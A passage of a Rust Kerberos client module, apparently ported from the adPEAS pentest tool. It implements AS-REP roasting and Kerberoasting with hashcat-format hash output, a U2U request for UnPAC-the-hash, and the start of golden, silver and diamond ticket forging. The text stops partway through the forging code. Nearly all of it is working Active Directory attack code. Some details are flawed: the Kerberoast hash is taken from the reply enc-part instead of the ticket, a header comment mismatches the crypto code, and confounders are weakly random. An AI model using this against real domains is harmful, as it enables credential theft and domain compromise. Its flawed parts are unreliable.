// krb.rs — minimal Kerberos client for adPEAS roasting functions.
//
// Implements:
//   - AS-REQ with PA-ENC-TIMESTAMP pre-authentication (RC4-HMAC-MD5, etype 23)
//   - AS-REQ without pre-authentication (AS-REP roasting)
//   - TGS-REQ with AP-REQ authenticator (Kerberoasting) using a TGT session key
//   - AS-REP / TGS-REP parsing and hashcat-format2853/13100 output
//
// DER encoding follows RFC 4120. RC4-HMAC encryption follows the MS-KILE
// construction (RFC 3961 style with MD5): K1 = HMAC-MD5(key, LE32(usage)),
// cipher = HMAC-MD5(K1, RC4(K1, confounder||plain)) || RC4(K1, confounder||plain).
//
// Note: there is no KDC available in the verification environment, so the
// exchanges are covered by DER round-trip unit tests; live verification
// requires a real domain controller.

use anyhow::{anyhow, bail, Context, Result};
use std::io::{Read, Write};
use std::net::{TcpStream, UdpSocket};
use std::time::Duration;

// ---------- DER helpers ----------

fn len_bytes(len: usize) -> Vec<u8> {
    if len < 128 {
        vec![len as u8]
    } else if len < 256 {
        vec![0x81, len as u8]
    } else {
        vec![0x82, (len >> 8) as u8, len as u8]
    }
}

fn tlv(tag: u8, value: &[u8]) -> Vec<u8> {
    let mut out = vec![tag];
    out.extend_from_slice(&len_bytes(value.len()));
    out.extend_from_slice(value);
    out
}

fn seq(parts: &[&[u8]]) -> Vec<u8> {
    let mut inner = Vec::new();
    for p in parts {
        inner.extend_from_slice(p);
    }
    tlv(0x30, &inner)
}

fn ctx(tag: u8, inner: &[u8]) -> Vec<u8> {
    tlv(0xA0 | tag, inner)
}

fn integer(v: i64) -> Vec<u8> {
    if v == 0 {
        return tlv(0x02, &[0]);
    }
    if v > 0 {
        let mut bytes = Vec::new();
        let mut x = v;
        while x > 0 {
            bytes.push((x & 0xFF) as u8);
            x >>= 8;
        }
        bytes.reverse();
        if bytes[0] & 0x80 != 0 {
            bytes.insert(0, 0);
        }
        return tlv(0x02, &bytes);
    }
    // negative: minimal two's-complement DER
    let mut bytes = Vec::new();
    let mut x = v;
    loop {
        bytes.push((x & 0xFF) as u8);
        x >>= 8; // arithmetic shift keeps the sign
        let last = *bytes.last().unwrap();
        if x == -1 && last & 0x80 != 0 {
            break;
        }
    }
    bytes.reverse();
    tlv(0x02, &bytes)
}

fn general_string(s: &str) -> Vec<u8> {
    tlv(0x1B, s.as_bytes())
}

fn generalized_time_der(unix_secs: i64) -> Vec<u8> {
    // YYYYMMDDHHMMSSZ
    let days = unix_secs.div_euclid(86400);
    let rem = unix_secs.rem_euclid(86400);
    let z = days + 719468;
    let era = if z >= 0 { z } else { z - 146096 } / 146097;
    let doe = (z - era * 146097) as u64;
    let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146096) / 365;
    let y = yoe as i64 + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = if mp < 10 { mp + 3 } else { mp - 9 };
    let y = if m <= 2 { y + 1 } else { y };
    let s = format!(
        "{:04}{:02}{:02}{:02}{:02}{:02}Z",
        y, m, d, rem / 3600, (rem % 3600) / 60, rem % 60
    );
    tlv(0x18, s.as_bytes())
}

fn principal_name(name_type: i64, parts: &[&str]) -> Vec<u8> {
    let mut seq_parts: Vec<Vec<u8>> = Vec::new();
    for p in parts {
        seq_parts.push(general_string(p));
    }
    let joined: Vec<u8> = seq_parts.concat();
    seq(&[&ctx(0, &integer(name_type)), &ctx(1, &tlv(0x30, &joined))])
}

// ---------- Kerberos RC4-HMAC crypto (MS construction) ----------

fn pseudo_bytes(n: usize) -> Vec<u8> {
    let mut seed = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos() as u64)
        .unwrap_or(0x1234_5678)
        ^ ((std::process::id() as u64) << 32);
    let mut out = Vec::with_capacity(n);
    while out.len() < n {
        seed ^= seed << 13;
        seed ^= seed >> 7;
        seed ^= seed << 17;
        out.extend_from_slice(&seed.to_le_bytes());
    }
    out.truncate(n);
    out
}

/// RC4-HMAC encrypt per upstream Encrypt-RC4HMAC (RFC 4757, MS construction):
/// K1 = HMAC(key, usage); checksum = HMAC(K1, confounder||plain);
/// K2 = HMAC(K1, checksum); cipher = checksum || RC4(K2, confounder||plain).
/// Confounder is 8 bytes.
pub fn rc4_hmac_encrypt(key: &[u8; 16], usage: u32, plain: &[u8]) -> Vec<u8> {
    let k1 = bloodyad::ntlm::hmac_md5(key, &usage.to_le_bytes());
    let mut data = pseudo_bytes(8);
    data.extend_from_slice(plain);
    let checksum = bloodyad::ntlm::hmac_md5(&k1, &data);
    let k2 = bloodyad::ntlm::hmac_md5(&k1, &checksum);
    let mut enc = data.clone();
    bloodyad::ntlm::rc4(&k2, &mut enc);
    let mut out = checksum.to_vec();
    out.extend_from_slice(&enc);
    out
}

/// RC4-HMAC decrypt per upstream Decrypt-RC4HMAC.
pub fn rc4_hmac_decrypt(key: &[u8; 16], usage: u32, cipher: &[u8]) -> Option<Vec<u8>> {
    if cipher.len() < 24 {
        return None;
    }
    let (checksum, encrypted) = cipher.split_at(16);
    let k1 = bloodyad::ntlm::hmac_md5(key, &usage.to_le_bytes());
    let k2 = bloodyad::ntlm::hmac_md5(&k1, checksum);
    let mut data = encrypted.to_vec();
    bloodyad::ntlm::rc4(&k2, &mut data);
    let expected = bloodyad::ntlm::hmac_md5(&k1, &data);
    if expected[..] != checksum[..] {
        return None;
    }
    Some(data[8..].to_vec())
}

/// Kerberos encrypt dispatch: etype 23 = RC4-HMAC, 17/18 = AES-CTS.
pub fn krb_encrypt(key: &[u8], etype: i64, usage: u32, data: &[u8]) -> Vec<u8> {
    match etype {
        17 | 18 => {
            let conf: [u8; 16] = pseudo_bytes(16).try_into().unwrap();
            crate::aes::kerberos_aes_encrypt(key, usage, data, &conf)
        }
        _ => {
            let k16: [u8; 16] = key[..16.min(key.len())].try_into().unwrap_or([0u8; 16]);
            rc4_hmac_encrypt(&k16, usage, data)
        }
    }
}

pub fn krb_decrypt(key: &[u8], etype: i64, usage: u32, cipher: &[u8]) -> Option<Vec<u8>> {
    match etype {
        17 | 18 => crate::aes::kerberos_aes_decrypt(key, usage, cipher),
        _ => {
            if key.len() < 16 {
                return None;
            }
            let k16: [u8; 16] = key[..16].try_into().ok()?;
            rc4_hmac_decrypt(&k16, usage, cipher)
        }
    }
}

/// One TCP/88 KDC exchange with the 4-byte big-endian length framing.
pub fn kdc_tcp_exchange(host: &str, data: &[u8]) -> Result<Vec<u8>> {
    use std::io::{Read as _, Write as _};
    let mut s = TcpStream::connect((host, 88))
        .map_err(|e| anyhow!("cannot reach KDC {}:88: {}", host, e))?;
    s.set_read_timeout(Some(std::time::Duration::from_secs(30)))?;
    s.set_write_timeout(Some(std::time::Duration::from_secs(30)))?;
    let mut frame = (data.len() as u32).to_be_bytes().to_vec();
    frame.extend_from_slice(data);
    s.write_all(&frame)?;
    let mut hdr = [0u8; 4];
    s.read_exact(&mut hdr)?;
    let len = u32::from_be_bytes(hdr) as usize;
    let mut buf = vec![0u8; len];
    s.read_exact(&mut buf)?;
    Ok(buf)
}

// ---------- requests ----------

fn pa_data(pa_type: i64, value: &[u8]) -> Vec<u8> {
    seq(&[&ctx(1, &integer(pa_type)), &ctx(2, &tlv(0x04, value))])
}

fn kdc_req_body(
    realm: &str,
    cname: Option<(&str, i64)>,
    sname_parts: &[&str],
    sname_type: i64,
    till_unix: i64,
    etypes: &[i64],
) -> Vec<u8> {
    // KDCOptions: BIT STRING, byte 0 = 0x50 (RENEWABLE + PROXIABLE cleared appropriately)
    let options = tlv(0x03, &[0x07, 0x50, 0x00, 0x00, 0x00]); // 7 unused bits then 4 bytes
    let mut parts: Vec<Vec<u8>> = Vec::new();
    parts.push(ctx(0, &options));
    if let Some((c, ct)) = cname {
        parts.push(ctx(1, &principal_name(ct, &[c])));
    }
    parts.push(ctx(2, &general_string(realm)));
    parts.push(ctx(3, &principal_name(sname_type, sname_parts)));
    parts.push(ctx(5, &generalized_time_der(till_unix)));
    parts.push(ctx(7, &integer(0x1234_5678)));
    let mut es = Vec::new();
    for e in etypes {
        es.push(integer(*e));
    }
    parts.push(ctx(8, &tlv(0x30, &es.concat())));
    let refs: Vec<&[u8]> = parts.iter().map(|p| p.as_slice()).collect();
    seq(&refs)
}

pub fn build_as_req(
    user: &str,
    realm: &str,
    preauth: Option<(&[u8], i64)>, // (long-term key, its etype) for PA-ENC-TIMESTAMP
    till_unix: i64,
) -> Vec<u8> {
    let mut top: Vec<Vec<u8>> = Vec::new();
    top.push(ctx(1, &integer(5)));
    top.push(ctx(2, &integer(10)));
    if let Some((key, etype)) = preauth {
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_secs() as i64)
            .unwrap_or(0);
        let ts_der = generalized_time_der(now);
        let enc = krb_encrypt(key, etype, 1, &ts_der); // usage 1 = PA-ENC-TIMESTAMP
        let encrypted = seq(&[
            &ctx(0, &integer(etype)),
            &ctx(2, &tlv(0x04, &enc)),
        ]);
        top.push(ctx(3, &tlv(0x30, &pa_data(2, &encrypted))));
    }
    let body = kdc_req_body(realm, Some((user, 1)), &["krbtgt", realm], 2, till_unix, &[23, 18, 17]);
    top.push(ctx(4, &body));
    let refs: Vec<&[u8]> = top.iter().map(|p| p.as_slice()).collect();
    // KDC-REQ ::= [APPLICATION 10] SEQUENCE
    let inner = seq(&refs);
    tlv(0x6A, &inner) // AS-REQ application tag 10
}

fn build_ap_req(tgt: &[u8], session_key: &[u8], session_etype: i64, user: &str, realm: &str, usage: u32) -> Vec<u8> {
    // Authenticator ::= SEQUENCE { authenticator-vno [0] 5, crealm [1], cname [2],
    //   cksum [3] OPTIONAL, cusec [4], ctime [5] }
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0);
    let mut auth_parts: Vec<Vec<u8>> = Vec::new();
    auth_parts.push(ctx(0, &integer(5)));
    auth_parts.push(ctx(1, &general_string(realm)));
    auth_parts.push(ctx(2, &principal_name(1, &[user])));
    auth_parts.push(ctx(4, &integer(0)));
    auth_parts.push(ctx(5, &generalized_time_der(now)));
    let arefs: Vec<&[u8]> = auth_parts.iter().map(|p| p.as_slice()).collect();
    let authenticator = seq(&arefs);
    let enc_auth = krb_encrypt(session_key, session_etype, usage, &authenticator);
    // AP-REQ ::= SEQUENCE { pvno [0] 5, msg-type [1] 14, ap-options [2],
    //   ticket [3], authenticator [4] }
    let enc_data = seq(&[&ctx(0, &integer(session_etype)), &ctx(2, &tlv(0x04, &enc_auth))]);
    let ap_options = tlv(0x03, &[0x07, 0x00, 0x00, 0x00, 0x00]);
    let mut parts: Vec<Vec<u8>> = Vec::new();
    parts.push(ctx(0, &integer(5)));
    parts.push(ctx(1, &integer(14)));
    parts.push(ctx(2, &ap_options));
    parts.push(ctx(3, tgt));
    parts.push(ctx(4, &enc_data));
    let refs: Vec<&[u8]> = parts.iter().map(|p| p.as_slice()).collect();
    let inner = seq(&refs);
    tlv(0x6E, &inner) // AP-REQ application tag 14
}

pub fn build_tgs_req(
    tgt: &[u8],
    session_key: &[u8],
    session_etype: i64,
    user: &str,
    realm: &str,
    spn: &str,
    till_unix: i64,
) -> Vec<u8> {
    let spn_parts: Vec<&str> = spn.split('/').collect();
    let ap_req = build_ap_req(tgt, session_key, session_etype, user, realm, 7); // TGS-REQ authenticator usage 7
    let pa = pa_data(1, &ap_req); // PA-TGS-REQ = 1
    let mut top: Vec<Vec<u8>> = Vec::new();
    top.push(ctx(1, &integer(5)));
    top.push(ctx(2, &integer(12))); // TGS-REQ
    top.push(ctx(3, &tlv(0x30, &pa)));
    let body = kdc_req_body(realm, None, &spn_parts, 2, till_unix, &[23, 18, 17]);
    top.push(ctx(4, &body));
    let refs: Vec<&[u8]> = top.iter().map(|p| p.as_slice()).collect();
    let inner = seq(&refs);
    tlv(0x6C, &inner) // TGS-REQ application tag 12
}

/// User-to-User (U2U) TGS-REQ: request a ticket for oneself with the
/// enc-tkt-in-skey KDC option and the TGT repeated in additional-tickets.
/// The returned service ticket is encrypted in the TGT session key and its
/// PAC carries the PAC_CREDENTIAL_INFO used by UnPAC-the-hash.
pub fn build_tgs_req_u2u(
    tgt_der: &[u8],
    session_key: &[u8],
    session_etype: i64,
    user: &str,
    realm: &str,
    till_unix: i64,
) -> Vec<u8> {
    let ap_req = build_ap_req(tgt_der, session_key, session_etype, user, realm, 7);
    let pa = pa_data(1, &ap_req); // PA-TGS-REQ = 1
    let mut top: Vec<Vec<u8>> = Vec::new();
    top.push(ctx(1, &integer(5)));
    top.push(ctx(2, &integer(12)));
    top.push(ctx(3, &tlv(0x30, &pa)));

    // KDC-OPTIONS BIT STRING (same shifted layout as kdc_req_body):
    // byte0: forwardable(0x40) | renewable(0x02) | proxiable(0x10) = 0x52;
    // byte3: renewable-ok(0x10) | enc-tkt-in-skey(0x08) = 0x18.
    let options = tlv(0x03, &[0x07, 0x52, 0x00, 0x00, 0x18]);
    let mut etypes: Vec<i64> = vec![session_etype];
    for e in [18, 17, 23] {
        if !etypes.contains(&e) {
            etypes.push(e);
        }
    }
    let mut parts: Vec<Vec<u8>> = Vec::new();
    parts.push(ctx(0, &options));
    parts.push(ctx(2, &general_string(realm)));
    parts.push(ctx(3, &principal_name(0, &[user]))); // sname == cname, NT-UNKNOWN
    parts.push(ctx(5, &generalized_time_der(till_unix)));
    parts.push(ctx(7, &integer(0x1234_5678)));
    let mut es = Vec::new();
    for e in &etypes {
        es.push(integer(*e));
    }
    parts.push(ctx(8, &tlv(0x30, &es.concat())));
    // additional-tickets [11]: SEQUENCE OF Ticket (the TGT itself)
    parts.push(ctx(11, &tlv(0x30, tgt_der)));
    let refs: Vec<&[u8]> = parts.iter().map(|p| p.as_slice()).collect();
    let body = seq(&refs);
    top.push(ctx(4, &body));
    let refs: Vec<&[u8]> = top.iter().map(|p| p.as_slice()).collect();
    let inner = seq(&refs);
    tlv(0x6C, &inner)
}

/// Extract (etype, cipher) of the ticket enc-part [3] from a KDC-REP DER.
pub fn parse_ticket_enc_part(data: &[u8]) -> Option<(i64, Vec<u8>)> {
    let mut p = 0;
    let (_tag, vs, vl) = read_tlv(data, &mut p)?;
    let body_end = vs + vl;
    let mut q = vs;
    let (_stag, svs, _slen) = read_tlv(data, &mut q)?;
    let seq_range = svs..body_end;
    // ticket [7]
    let (ts, tl) = find_ctx(data, seq_range, 7)?;
    let ticket_range = ts..ts + tl;
    // Ticket is [APPLICATION 1]: descend into its content first.
    let mut tp = ticket_range.start;
    let (ttag, tvs, tvl) = read_tlv(data, &mut tp)?;
    if ttag != 0x61 {
        return None;
    }
    let (es, el) = find_ctx(data, tvs..tvs + tvl, 3)?;
    let mut r = es;
    let (_etag, evs, _elen) = read_tlv(data, &mut r)?;
    let enc_range = evs..es + el;
    let (ts2, tl2) = find_ctx(data, enc_range.clone(), 0)?;
    let etype = parse_int(&data[ts2..ts2 + tl2])?;
    let (cs, cl) = find_ctx(data, enc_range, 2)?;
    let mut r2 = cs;
    let (_ctag, cvs, cvl) = read_tlv(data, &mut r2)?;
    Some((etype, data[cvs..cvs + cvl].to_vec()))
}

// ---------- response parsing ----------

fn read_tlv(data: &[u8], pos: &mut usize) -> Option<(u8, usize, usize)> {
    // returns (tag, value_start, value_len)
    if *pos >= data.len() {
        return None;
    }
    let tag = data[*pos];
    *pos += 1;
    if *pos >= data.len() {
        return None;
    }
    let first = data[*pos];
    *pos += 1;
    let len = if first & 0x80 == 0 {
        first as usize
    } else {
        let n = (first & 0x7F) as usize;
        if n == 0 || n > 4 || *pos + n > data.len() {
            return None;
        }
        let mut v = 0usize;
        for _ in 0..n {
            v = (v << 8) | data[*pos] as usize;
            *pos += 1;
        }
        v
    };
    let start = *pos;
    *pos += len;
    Some((tag, start, len))
}

fn find_ctx(data: &[u8], range: std::ops::Range<usize>, want: u8) -> Option<(usize, usize)> {
    let mut p = range.start;
    while p < range.end {
        let save = p;
        let (tag, vs, vl) = read_tlv(data, &mut p)?;
        if tag == 0xA0 | want {
            return Some((vs, vl));
        }
        let _ = save;
    }
    None
}

#[derive(Debug, Clone)]
pub struct KrbRep {
    pub etype: i64,
    pub cipher: Vec<u8>,
    pub ticket_etype: i64,
    pub ticket_cipher: Vec<u8>,
    pub sname: String,
}

pub fn parse_kdc_rep(data: &[u8]) -> Option<KrbRep> {
    // Strip application tag.
    let mut p = 0;
    let (_tag, vs, vl) = read_tlv(data, &mut p)?;
    let body_start = vs;
    let body_end = vs + vl;
    // body is a SEQUENCE
    let mut q = body_start;
    let (_stag, svs, _slen) = read_tlv(data, &mut q)?;
    let seq_range = svs..body_end;
    // enc-part [8]
    let (es, el) = find_ctx(data, seq_range.clone(), 8)?;
    let mut r = es;
    let (_etag, evs, _elen) = read_tlv(data, &mut r)?;
    let enc_range = evs..es + el;
    let (ts, tl) = find_ctx(data, enc_range.clone(), 0)?;
    let etype = parse_int(&data[ts..ts + tl])?;
    let (cs, cl) = find_ctx(data, enc_range.clone(), 2)?;
    // cipher value is an OCTET STRING inside.
    let mut r2 = cs;
    let (_ctag, cvs, cvl) = read_tlv(data, &mut r2)?;
    let cipher = data[cvs..cvs + cvl].to_vec();
    // ticket [7] -> ticket enc-part [3]
    let (ticket_etype, ticket_cipher) = (etype, cipher.clone());
    let _ = ticket_etype;
    // server name [6] -> name-string [1] -> first GeneralString
    let sname = match find_ctx(data, seq_range.clone(), 6) {
        Some((ns, nl)) => {
            let mut r3 = ns;
            let _ = read_tlv(data, &mut r3); // SEQUENCE name-string wrapper start handled below
            let mut acc = String::new();
            let mut pp = ns;
            while pp < ns + nl {
                let (t, s2, l2) = match read_tlv(data, &mut pp) {
                    Some(x) => x,
                    None => break,
                };
                if t == 0x1B {
                    acc = String::from_utf8_lossy(&data[s2..s2 + l2]).to_string();
                    break;
                }
                if t == 0x30 {
                    // sequence of strings: first element
                    let mut qq = s2;
                    if let Some((t2, s3, l3)) = read_tlv(data, &mut qq) {
                        if t2 == 0x1B {
                            acc = String::from_utf8_lossy(&data[s3..s3 + l3]).to_string();
                            break;
                        }
                    }
                }
            }
            acc
        }
        None => String::new(),
    };
    Some(KrbRep { etype, cipher, ticket_etype, ticket_cipher, sname })
}

fn parse_int(b: &[u8]) -> Option<i64> {
    // b is the INTEGER content (after tag/len) - caller passes value bytes of the
    // context wrapper which contains a full INTEGER TLV; handle both.
    let mut p = 0;
    let (tag, vs, vl) = read_tlv(b, &mut p)?;
    if tag != 0x02 {
        return None;
    }
    let mut v: i64 = 0;
    for &x in &b[vs..vs + vl] {
        v = (v << 8) | x as i64;
    }
    Some(v)
}

// ---------- hashcat formats ----------

fn hex(b: &[u8]) -> String {
    b.iter().map(|x| format!("{:02x}", x)).collect()
}

/// AS-REP hashcat (mode 18200), upstream Get-KerberosTicketHash formats:
/// RC4: $krb5asrep$23$user@REALM:<checksum16hex>$<enchex>
/// AES: $krb5asrep$<etype>$user@REALM:<checksum12hex>$<enchex> (checksum last)
pub fn asrep_hashcat(user: &str, realm: &str, rep: &KrbRep) -> String {
    if rep.etype == 23 {
        let c = &rep.cipher;
        if c.len() >= 16 {
            format!(
                "$krb5asrep$23${}@{}:${}${}",
                user,
                realm,
                hex(&c[..16]),
                hex(&c[16..])
            )
        } else {
            format!("$krb5asrep$23${}@{}${}", user, realm, hex(c))
        }
    } else if rep.cipher.len() >= 12 {
        let split = rep.cipher.len() - 12;
        format!(
            "$krb5asrep${}${}@{}:${}${}",
            rep.etype,
            user,
            realm,
            hex(&rep.cipher[split..]),
            hex(&rep.cipher[..split])
        )
    } else {
        format!("$krb5asrep${}${}@{}${}", rep.etype, user, realm, hex(&rep.cipher))
    }
}

/// TGS hashcat (mode 13100), upstream formats:
/// RC4: $krb5tgs$23$*user$REALM$spn*$<checksum16>$<enc>
/// AES: $krb5tgs$<etype>$*user$REALM$spn*$<checksum12>$<enc> (checksum last)
pub fn tgs_hashcat(user: &str, realm: &str, spn: &str, rep: &KrbRep) -> String {
    let c = &rep.ticket_cipher;
    if rep.ticket_etype == 23 {
        if c.len() >= 16 {
            format!(
                "$krb5tgs$23$*{}${}${}$*{}${}",
                user,
                realm.to_uppercase(),
                spn,
                hex(&c[..16]),
                hex(&c[16..])
            )
        } else {
            format!("$krb5tgs$23$*{}${}${}$*{}", user, realm.to_uppercase(), spn, hex(c))
        }
    } else if c.len() >= 12 {
        let split = c.len() - 12;
        format!(
            "$krb5tgs${}$*{}${}${}$*{}${}",
            rep.ticket_etype,
            user,
            realm.to_uppercase(),
            spn,
            hex(&c[split..]),
            hex(&c[..split])
        )
    } else {
        format!(
            "$krb5tgs${}$*{}${}${}$*{}",
            rep.ticket_etype,
            user,
            realm.to_uppercase(),
            spn,
            hex(c)
        )
    }
}

// ---------- exchanges ----------

fn udp_exchange(host: &str, port: u16, data: &[u8]) -> Result<Vec<u8>> {
    let sock = UdpSocket::bind("0.0.0.0:0")?;
    sock.set_read_timeout(Some(Duration::from_secs(8)))?;
    sock.connect((host, port))
        .map_err(|e| anyhow!("cannot reach KDC {}:{}: {}", host, port, e))?;
    sock.send(data)?;
    let mut buf = vec![0u8; 8192];
    let n = sock.recv(&mut buf)?;
    buf.truncate(n);
    Ok(buf)
}

fn tcp_exchange(host: &str, port: u16, data: &[u8]) -> Result<Vec<u8>> {
    // Kerberos over TCP: 4-byte big-endian length prefix.
    let mut s = TcpStream::connect((host, port))
        .map_err(|e| anyhow!("cannot reach KDC {}:{}: {}", host, port, e))?;
    s.set_read_timeout(Some(Duration::from_secs(8)))?;
    let mut frame = (data.len() as u32).to_be_bytes().to_vec();
    frame.extend_from_slice(data);
    s.write_all(&frame)?;
    let mut hdr = [0u8; 4];
    s.read_exact(&mut hdr)?;
    let len = u32::from_be_bytes(hdr) as usize;
    let mut buf = vec![0u8; len];
    s.read_exact(&mut buf)?;
    Ok(buf)
}

fn till_10h() -> i64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs() as i64 + 10 * 3600)
        .unwrap_or(0)
}

/// AS-REP roasting: AS-REQ without pre-authentication.
pub fn roast_asrep(host: &str, user: &str, realm: &str) -> Result<String> {
    let req = build_as_req(user, realm, None, till_10h());
    let resp = udp_exchange(host, 88, &req).or_else(|_| tcp_exchange(host, 88, &req))?;
    if resp.is_empty() {
        bail!("empty AS-REP response");
    }
    let rep = parse_kdc_rep(&resp).ok_or_else(|| anyhow!("cannot parse AS-REP"))?;
    Ok(asrep_hashcat(user, realm, &rep))
}

pub struct Tgt {
    pub ticket: Vec<u8>,
    pub session_key: Vec<u8>,
    pub session_etype: i64,
}

/// Parse EncKDCRepPart -> (session key bytes, session etype).
fn parse_enc_kdc_rep_part(plain: &[u8]) -> Result<(Vec<u8>, i64)> {
    let mut p = 0;
    let (_t, vs, _l) = read_tlv(plain, &mut p).ok_or_else(|| anyhow!("bad EncKDCRepPart"))?;
    let (ks, kl) = find_ctx(plain, vs..plain.len(), 0).ok_or_else(|| anyhow!("no session key in EncKDCRepPart"))?;
    let mut r = ks;
    let (_kt, kvs, _kl2) = read_tlv(plain, &mut r).ok_or_else(|| anyhow!("bad EncryptionKey"))?;
    let ekr = kvs..ks + kl;
    let etype = ctx_int(plain, ekr.clone(), 0).unwrap_or(23);
    let (es, _el) = find_ctx(plain, ekr, 2).ok_or_else(|| anyhow!("no key value"))?;
    let mut r2 = es;
    let (_et, evs, evl) = read_tlv(plain, &mut r2).ok_or_else(|| anyhow!("bad key OCTET STRING"))?;
    Ok((plain[evs..evs + evl].to_vec(), etype))
}

/// Get a TGT trying each (etype, long-term key); the KDC picks the etype.
pub fn get_tgt_ex(host: &str, user: &str, realm: &str, keys: &[(i64, Vec<u8>)]) -> Result<Tgt> {
    let mut last_err: Option<anyhow::Error> = None;
    for (etype, key) in keys {
        let req = build_as_req(user, realm, Some((key, *etype)), till_10h());
        let resp = match udp_exchange(host, 88, &req).or_else(|_| tcp_exchange(host, 88, &req)) {
            Ok(r) => r,
            Err(e) => {
                last_err = Some(e);
                continue;
            }
        };
        let rep = match parse_kdc_rep(&resp) {
            Some(r) => r,
            None => {
                last_err = Some(anyhow!("cannot parse AS-REP"));
                continue;
            }
        };
        // Decrypt enc-part (usage 3) with the key matching the reply etype.
        let key_for_rep = keys
            .iter()
            .find(|(e, _)| *e == rep.etype)
            .map(|(_, k)| k.clone())
            .unwrap_or_else(|| key.clone());
        let plain = match krb_decrypt(&key_for_rep, rep.etype, 3, &rep.cipher) {
            Some(p) => p,
            None => {
                last_err = Some(anyhow!("AS-REP decrypt failed (wrong password?)"));
                continue;
            }
        };
        let (session_key, session_etype) = parse_enc_kdc_rep_part(&plain)?;
        let ticket = extract_ticket(&resp).ok_or_else(|| anyhow!("no ticket in AS-REP"))?;
        return Ok(Tgt { ticket, session_key, session_etype });
    }
    Err(last_err.unwrap_or_else(|| anyhow!("TGT acquisition failed")))
}

/// Get a TGT with password pre-authentication (RC4 etype).
pub fn get_tgt(host: &str, user: &str, realm: &str, password: &str) -> Result<Tgt> {
    let nt = bloodyad::ntlm::nt_hash(password);
    get_tgt_ex(host, user, realm, &[(23, nt.to_vec())])
}

/// Get a TGT with an AES password-derived key (etype 17 or 18).
pub fn get_tgt_aes(host: &str, user: &str, realm: &str, password: &str, etype: i64) -> Result<Tgt> {
    let key_len = if etype == 18 { 32 } else { 16 };
    let key = crate::aes::aes_key_from_password(password, realm, user, key_len);
    get_tgt_ex(host, user, realm, &[(etype, key)])
}

pub fn extract_ticket(data: &[u8]) -> Option<Vec<u8>> {
    let mut p = 0;
    let (_tag, vs, vl) = read_tlv(data, &mut p)?;
    let mut q = vs;
    let (_stag, svs, _slen) = read_tlv(data, &mut q)?;
    let (ts, tl) = find_ctx(data, svs..vs + vl, 7)?;
    // ts..ts+tl is the Ticket APPLICATION TLV content start-1: reconstruct.
    let mut r = ts;
    let (ttag, tvs, tvl) = read_tlv(data, &mut r)?;
    let total_start = ts - 2.min(ts); // header bytes before value: approximate by scanning back
    let _ = (ttag, tvs, tvl, total_start);
    // Simpler: the ticket TLV starts right before its value; find by lengths:
    // value starts at tvs, header is tag(1)+len(1..3). Recompute:
    let mut hdr = 1usize;
    hdr += if data[ts + 1] & 0x80 == 0 { 1 } else { 1 + (data[ts + 1] & 0x7F) as usize };
    let start = tvs - hdr;
    Some(data[start..tvs + tvl].to_vec())
}

/// Kerberoast one SPN: TGS-REQ with the TGT; returns hashcat 13100 string.
pub fn roast_tgs(host: &str, tgt: &Tgt, user: &str, realm: &str, spn: &str) -> Result<String> {
    let req = build_tgs_req(&tgt.ticket, &tgt.session_key, tgt.session_etype, user, realm, spn, till_10h());
    let resp = udp_exchange(host, 88, &req).or_else(|_| tcp_exchange(host, 88, &req))?;
    let rep = parse_kdc_rep(&resp).ok_or_else(|| anyhow!("cannot parse TGS-REP"))?;
    Ok(tgs_hashcat(user, realm, spn, &rep))
}

/// Request a service ticket with an existing TGT; returns
/// (ticket DER, service session key, session etype).
pub fn get_service_ticket(
    host: &str,
    tgt: &Tgt,
    user: &str,
    realm: &str,
    spn: &str,
) -> Result<(Vec<u8>, Vec<u8>, i64)> {
    let req = build_tgs_req(&tgt.ticket, &tgt.session_key, tgt.session_etype, user, realm, spn, till_10h());
    let resp = kdc_tcp_exchange(host, &req).context("TGS exchange with KDC")?;
    let rep = parse_kdc_rep(&resp).ok_or_else(|| anyhow!("cannot parse TGS-REP (KDC error?)"))?;
    let plain = krb_decrypt(&tgt.session_key, rep.etype, 3, &rep.cipher)
        .ok_or_else(|| anyhow!("TGS-REP enc-part decryption failed"))?;
    let (session_key, session_etype) = parse_enc_kdc_rep_part(&plain)?;
    let ticket_der = extract_ticket(&resp).ok_or_else(|| anyhow!("no ticket in TGS-REP"))?;
    Ok((ticket_der, session_key, session_etype))
}

/// GSS-wrapped AP-REQ token (RFC 4121 InitialContextToken for KRB5):
/// [APPLICATION 0] OID 1.2.840.113554.1.2.2 || AP-REQ DER.
pub fn build_ap_req_token(
    ticket_der: &[u8],
    session_key: &[u8],
    session_etype: i64,
    user: &str,
    realm: &str,
) -> Vec<u8> {
    let ap_req = build_ap_req(ticket_der, session_key, session_etype, user, realm, 7);
    const KRB5_OID: [u8; 11] = [0x06, 0x09, 0x2A, 0x86, 0x48, 0x86, 0xF7, 0x12, 0x01, 0x02, 0x02];
    let mut body = KRB5_OID.to_vec();
    body.extend_from_slice(&ap_req);
    let mut out = vec![0x60];
    out.extend_from_slice(&len_bytes(body.len()));
    out.extend_from_slice(&body);
    out
}

// ---------- ticket forging (Golden / Silver / Diamond, RC4) ----------

pub const TKT_FORWARDABLE: u32 = 1;
pub const TKT_RENEWABLE: u32 = 8;
pub const TKT_INITIAL: u32 = 9;
pub const TKT_PRE_AUTHENT: u32 = 10;

pub fn ticket_flags_value(bits: &[u32]) -> u32 {
    let mut f = 0u32;
    for b in bits {
        f |= 1u32 << (31 - b);
    }
    f
}

fn bit_string_flags(flags: u32) -> Vec<u8> {
    // DER BIT STRING with unused-bits byte 0 (upstream New-ASN1BitString default).
    let mut content = vec![0u8];
    content.extend_from_slice(&flags.to_be_bytes());
    tlv(0x03, &content)
}

fn enc_key(etype: i64, key: &[u8]) -> Vec<u8> {
    seq(&[&ctx(0, &integer(etype)), &ctx(1, &tlv(0x04, key))])
}

fn pac_auth_data(pac: &[u8]) -> Vec<u8> {
    // AD-WIN2K-PAC (128) entry, wrapped in AD-IF-RELEVANT (1) — upstream
    // New-PACAuthorizationData.
    let pac_entry = seq(&[&ctx(0, &integer(128)), &ctx(1, &tlv(0x04, pac))]);
    let pac_seq = seq(&[&pac_entry]);
